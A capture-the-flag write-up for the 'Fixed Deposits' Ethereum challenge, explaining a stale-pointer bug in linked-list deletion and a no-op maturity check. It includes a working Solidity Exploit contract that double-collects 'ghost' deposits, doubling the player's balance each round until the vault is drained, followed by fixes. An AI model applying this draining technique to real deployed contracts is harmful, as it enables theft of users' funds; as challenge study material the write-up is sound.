# Fixed Deposits — CTF Write-Up

**Challenge author:** Runtime Verification  
**Category:** Smart Contract / EVM  

---

## Goal

```solidity
function isSolved() external view returns (bool) {
    return token.balanceOf(address(vault)) < vaultInitialBalance / 2;
}
```

At deployment:
- Vault reserve: **500,000 tokens**
- Player starting balance: **20,000 tokens**
- Target: drain vault below **250,000 tokens**

The gap is enormous relative to the player's initial balance — the challenge requires finding a flaw that lets a small balance extract a disproportionately large amount.

---

## Architecture

The system is three contracts:

| Contract | Role |
|---|---|
| `CtfDepositToken` | Plain ERC-20 token |
| `DepositVault` | Token custody. Only `Challenge` can release funds. |
| `Challenge` | Deposit manager: linked-list bookkeeping, settlement, early withdrawal |

The deposit list is a **singly-linked list sorted ascending by owner address**. Settlement is done in batch by iterating the full list.

Key flows:
- `deposit(owner, amount, maturity)` — inserts a node, pulls tokens into vault
- `withdrawDeposit()` / `withdrawAll()` — early exit, returns principal without interest
- `removeCompleted()` — iterates list, pays matured deposits (principal + interest), limited to **4 calls total**

`removeCompleted()` is the most sensitive function because it is the only path that pays interest from the shared reserve.

---

## Vulnerability 1: Stale `previousNode` in `removeCompleted()`

```solidity
function removeCompleted() external settlementAllowed {
    bytes32 currentNode  = depositsList.head;
    bytes32 previousNode = currentNode;
    // ...
    while (currentNode != NULL_NODE) {
        bytes32 next = depositsList.deposits[currentNode].next;
        if (block.timestamp >= Timestamp.unwrap(depositsList.deposits[currentNode].info.maturity)) {
            // ... pay deposit ...
            deleteNode(currentNode, previousNode);
        }
        previousNode = currentNode;   // ← BUG: updated whether or not the node was deleted
        currentNode = next;
    }
}
```

After `deleteNode(currentNode, previousNode)` removes a node from the list, `previousNode` is unconditionally set to that now-detached node. The correct behaviour is to only update `previousNode` when the current node was **not** deleted.

`deleteNode` writes through the previous pointer:

```solidity
function deleteNode(bytes32 depositId, bytes32 previous) internal {
    if (depositId == depositsList.head) {
        depositsList.head = depositsList.deposits[depositId].next;
    } else {
        depositsList.deposits[previous].next = depositsList.deposits[depositId].next;
    }
}
```

When `previous` is already detached, the `else` branch writes to the `next` field of a node that is no longer reachable from the list head — the deposit being "deleted" is paid but stays in the live list.

### Exact removal pattern

Given a **non-matured blocker** followed by N matured player deposits:

```
blocker(non-matured) → D1 → D2 → D3 → D4 → D5 → ...
```

| Step | Node processed | `previousNode` entering step | `deleteNode(node, prev)` | Live list mutated? | Node removed? |
|------|---------------|------------------------------|--------------------------|--------------------|---------------|
| 1 | blocker | blocker | — (skipped) | — | No |
| 2 | D1 | blocker ✓ (in list) | `blocker.next = D2` | Yes | **Yes** |
| 3 | D2 | D1 ✗ (detached) | `D1.next = D3` | No | **No — ghost** |
| 4 | D3 | D2 ✓ (still in list) | `D2.next = D4` | Yes | **Yes** |
| 5 | D4 | D3 ✗ (detached) | `D3.next = D5` | No | **No — ghost** |
| 6 | D5 | D4 ✓ (in list) | `D4.next = D6` | Yes | **Yes** |

The pattern is strict: **odd-indexed deposits are properly removed; even-indexed deposits are paid but remain in the live list as ghosts**.

---

## Vulnerability 2: Maturity Validation Is a No-Op Minimum

```solidity
modifier valid(Timestamp maturity) {
    // Comment: "Enforce minimum maturity of 90 days"
    require(
        Timestamp.unwrap(maturity) >= block.timestamp,
        "maturity must be at least 90 days in the future"
    );
    _;
}
```

The comment and revert string claim a 90-day minimum, but the code only checks `maturity >= block.timestamp`. Setting `maturity = block.timestamp` is accepted.

This matters: if a contract calls `deposit(..., block.timestamp)` and `removeCompleted()` in the **same transaction**, both execute under the same `block.timestamp`, so:

- `valid` check: `block.timestamp >= block.timestamp` → passes
- `removeCompleted` settlement check: `block.timestamp >= maturity` → passes immediately

Deposits can be made **instantly settleable** without any timestamp manipulation, purely by calling from within a Solidity contract.

---

## Initial (Failed) Approach: Interest Amplification via Time Warp

The natural read of the bug leads to a time-warp exploit:

1. Create a non-matured blocker deposit (owner < player address).
2. Create 4 large player deposits with maturity 100 years in the future.
3. `evm_increaseTime` / `anvil_setNextBlockTimestamp` to jump past maturity.
4. Call `removeCompleted()` four times — triangular payout, each call re-settling a smaller suffix.

With 100-year deposits worth 5,000 tokens each, each deposit earns ~50,000 tokens of interest. Across 10 effective payouts (4+3+2+1), total payout ≈ 550,000 — enough to solve.

**The hosted RPC blocked all timestamp-control methods:**

```
{'code': -32600, 'message': 'forbidden jsonrpc method'}
```

Methods tried: `evm_setNextBlockTimestamp`, `evm_increaseTime`, `anvil_setNextBlockTimestamp`, `anvil_increaseTime`, `hardhat_setNextBlockTimestamp`, `hardhat_increaseTime`, `anvil_setBlockTimestampInterval`.

---

## Final Approach: Principal Doubling via Ghost Deposits + `withdrawAll()`

Without time travel, interest is zero (duration = 0). But the ghost deposit mechanic combined with `withdrawAll()` enables a principal-doubling loop that requires **no timestamp manipulation**.

### The key combination

After `removeCompleted()` pays all N deposits (both the properly-removed odd ones and the ghost even ones), the even-indexed deposits still live in the linked list with their `amount` field untouched.

`withdrawAll()` traverses the live list and releases every deposit owned by the caller with `amount > 0`:

```solidity
function withdrawAll() external {
    address owner = msg.sender;
    bytes32 current = depositsList.head;
    while (current != NULL_NODE) {
        if (depositsList.deposits[current].info.owner == owner) {
            uint256 amount = depositsList.deposits[current].info.amount;
            if (amount > 0) {
                try vault.release(owner, amount) {
                    depositsList.deposits[current].info.amount = 0;
                } catch { continue; }
            }
        }
        current = depositsList.deposits[current].next;
    }
}
```

Calling `withdrawAll()` immediately after `removeCompleted()` recovers the principal of every even-indexed ghost deposit. Those deposits were already paid by `removeCompleted()` — this is a **second payment of the same principal**.

### Maximising the per-round multiplier

With N equal-sized deposits, the alternating pattern means exactly half (by count) remain as ghosts. Each round, `removeCompleted()` returns P and `withdrawAll()` returns P/2, giving a **1.5× multiplier**.

Over 4 rounds: 20k → 30k → 45k → 67.5k → 101k. Total vault drain ≈ 81k. Far short of 250k.

**The fix:** make odd-indexed deposits 1 wei (they are properly removed, so losing them costs almost nothing) and even-indexed deposits large (they become the ghosts recovered by `withdrawAll()`). This concentrates almost all the value in the recoverable half:

```
Invested P:
  N/2 odd  deposits × 1 wei  → properly removed  (≈ 0 wasted)
  N/2 even deposits × 2P/N   → ghost, recovered  (≈ P recovered)

removeCompleted() pays  ≈ P
withdrawAll()    pays  ≈ P
Per round: player balance ≈ 2×
```

Four rounds at ~2× each:

| Round | Player (approx) | Vault drain (approx) | Vault (approx) |
|-------|----------------|----------------------|----------------|
| Start | 20,000 | — | 500,000 |
| 1 | 40,000 | 20,000 | 480,000 |
| 2 | 80,000 | 40,000 | 440,000 |
| 3 | 160,000 | 80,000 | 360,000 |
| 4 | 320,000 | 160,000 | **200,000 ✓** |

### Why an Exploit contract is required

An external call from Python cannot know the exact `block.timestamp` at which the transaction will be mined. If `maturity` is set to the previous block's timestamp, the deposit transaction mines in a new block with a higher timestamp, causing the `valid` check to fail.

The solution is a Solidity `Exploit` contract that calls `deposit()` and `removeCompleted()` in the **same transaction**, where `block.timestamp` is the same for both:

```solidity
contract Exploit {
    function attack(uint256 n, bool createBlocker) external {
        // Round 1 only: create blocker (address(1) sorts before this contract)
        if (createBlocker) {
            challenge.deposit(address(1), 1, block.timestamp + 400 * 365 days);
        }

        uint256 balance = token.balanceOf(address(this));
        uint256 halfN   = n / 2;
        uint256 perLarge = (balance - halfN) / halfN;  // 1 wei reserved per odd deposit

        for (uint256 i = 0; i < n; i++) {
            // Odd-indexed (0-based even): 1 wei — will be properly removed
            // Even-indexed (0-based odd): large — will remain as ghost
            uint256 amount = (i % 2 == 0) ? 1 : perLarge;
            challenge.deposit(address(this), amount, block.timestamp);
        }

        challenge.removeCompleted();  // same block → all deposits mature immediately
        challenge.withdrawAll();      // recovers the large ghost deposits

        token.transfer(player, token.balanceOf(address(this)));
    }
}
```

The `Exploit` contract is set as the deposit `owner`, so `withdrawAll()` (called by the `Exploit` contract) finds the correct ghost deposits.

### Full execution sequence

```
deploy Exploit contract
  ↓
Round 1:
  player → transfer 20,000 → Exploit
  Exploit.attack(20, createBlocker=true)
    create blocker (1 token, address(1), far maturity)
    create D1(1), D2(large), D3(1), D4(large), ..., D19(1), D20(large)
    removeCompleted() → pays all 20, removes D1,D3,...,D19 (odd), ghosts D2,D4,...,D20
    withdrawAll()     → recovers D2,D4,...,D20 (large ghosts)
    transfer ~40,000 → player

Round 2–4: same, reusing the blocker (createBlocker=false)
  old zero-amount ghosts from prior rounds stay in list but are skipped by withdrawAll

isSolved() → true
```

---

## Exploit Outcome

```
[initial] player=20,000.0000  vault=500,000.0000  settlements=0
[R1 done] player=40,000.0000  vault=480,000.0000  settlements=1
[R2 done] player=80,000.0000  vault=440,000.0000  settlements=2
[R3 done] player=160,000.0000 vault=360,000.0000  settlements=3
[R4 done] player=320,000.0000 vault=200,000.0000  settlements=4
isSolved: True
```

---

## Vulnerability Summary

| # | Location | Description | Impact |
|---|----------|-------------|--------|
| 1 | `removeCompleted()` — `previousNode` update | After deleting a node, `previousNode` is set to the deleted (detached) node. Subsequent deletions write through a stale pointer and leave even-indexed deposits in the live list. | Deposits paid multiple times; direct vault drain |
| 2 | `valid()` modifier | Comment/revert string says "90 days minimum" but check only enforces `>= block.timestamp`. | Deposits with `maturity = block.timestamp` are instantly mature, eliminating the need for any privileged time-manipulation RPC call |

---

## Fix

**Bug 1** — only advance `previousNode` when the current node was **not** deleted:

```solidity
if (block.timestamp >= Timestamp.unwrap(depositsList.deposits[currentNode].info.maturity)) {
    // ... pay ...
    deleteNode(currentNode, previousNode);
    // do NOT update previousNode here — it should remain the last live node
} else {
    previousNode = currentNode;
}
```

**Bug 2** — enforce the intended minimum:

```solidity
require(
    Timestamp.unwrap(maturity) >= block.timestamp + 90 days,
    "maturity must be at least 90 days in the future"
);
```

---

## Key Takeaways

**Linked-list deletion during iteration is a common audit target.** A one-line mistake in pointer bookkeeping (`previousNode = currentNode` applied unconditionally) broke the invariant that "every paid deposit is removed exactly once." The error is invisible in normal single-call tests but becomes dangerous when settlement is repeated.

**Comments are not code.** The maturity check said "90 days" but enforced zero. That mismatch converted a scheduling safeguard into a no-op, enabling instant-maturity deposits from inside a contract.

**Environmental constraints change the attack surface but not always in the way expected.** Blocking timestamp manipulation did not block this challenge — it redirected the exploit from interest-amplification to a principal-doubling loop that needs no special RPC access at all.

**Batching exploit steps in a single transaction eliminates timing race conditions.** Calling `deposit()` and `removeCompleted()` from the same Solidity function guarantees both see the same `block.timestamp`, making `maturity = block.timestamp` valid and immediately settleable without any coordination.
